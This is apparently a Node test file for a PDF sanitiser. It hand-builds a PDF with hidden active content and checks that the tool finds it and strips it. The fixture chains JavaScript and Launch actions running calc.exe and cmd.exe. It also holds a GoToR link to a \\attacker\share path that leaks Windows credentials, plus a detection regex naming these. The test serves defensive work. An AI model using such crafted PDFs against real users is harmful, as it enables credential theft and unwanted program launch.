// Active content hidden where a scan of numbered objects alone does not look (OWASP A08): an action chained in
// /Next inside an /OpenAction written in place, an annotation written inside a page's /Annots with a Launch
// action, a GoToR to a \\server\share path (leaks Windows credentials), an action inside an action.
// Run: node tests/active-chain.test.mjs
import * as mupdf from "../web/vendor/mupdf/mupdf.js";
import { PDF } from "../web/lib.js";

let fails = 0;
const ok = (c, m) => { console.log((c ? "  ok   " : "  FAIL ") + m); if (!c) fails++; };

// a hand-written PDF (MuPDF rebuilds the cross-reference table)
const src = `%PDF-1.7
1 0 obj << /Type /Catalog /Pages 2 0 R
  /OpenAction << /S /GoTo /D [3 0 R /Fit] /Next << /S /JavaScript /JS (app.alert\\(1\\)) /Next [ << /S /Launch /F (calc.exe) >> ] >> >> >>
endobj
2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj
3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 300 300] /Contents 4 0 R
  /Annots [ << /Type /Annot /Subtype /Link /Rect [10 10 100 40] /A << /S /Launch /F (cmd.exe) >> >>
            << /Type /Annot /Subtype /Link /Rect [10 50 100 80] /A << /S /GoToR /F (\\\\\\\\attacker\\\\share\\\\x.pdf) /D [0 /Fit] >> >>
            << /Type /Annot /Subtype /Link /Rect [10 90 100 120] /A << /S /URI /URI (https://example.com/ok) >> >> ] >>
endobj
4 0 obj << /Length 44 >> stream
BT /F1 12 Tf 20 200 Td (Hello) Tj ET
endstream
endobj
trailer << /Root 1 0 R >>
%%EOF
`;
const bytes = new TextEncoder().encode(src);
const pdf = await PDF.open(bytes);
const found = pdf.activeContent();
ok(found.kinds.JavaScript >= 1, "a script chained in /Next of an /OpenAction written in place is found");
ok(found.kinds.Launch >= 2, "Launch actions in a chain and in an annotation written inside /Annots are found");
ok(found.kinds.GoToR >= 1, "a GoToR to a \\\\server\\share path is found");
await pdf.removeActiveContent();
ok(pdf.activeContent().total === 0, "after Remove: nothing active is left");
const out = await pdf.save();
const txt = new TextDecoder("latin1").decode(out);
ok(!/\/JavaScript|\/Launch|\/GoToR|calc\.exe|cmd\.exe|attacker/.test(txt), "the saved file holds no script, launch, remote file or path");
ok(/https:\/\/example\.com\/ok/.test(txt), "a plain web link is kept");
const d = mupdf.Document.openDocument(out, "application/pdf");
ok(d.countPages() === 1 && /Hello/.test(d.loadPage(0).toStructuredText().asText()), "the page and its text are intact");
console.log(fails ? `${fails} FAILED` : "all ok");
process.exit(fails ? 1 : 0);
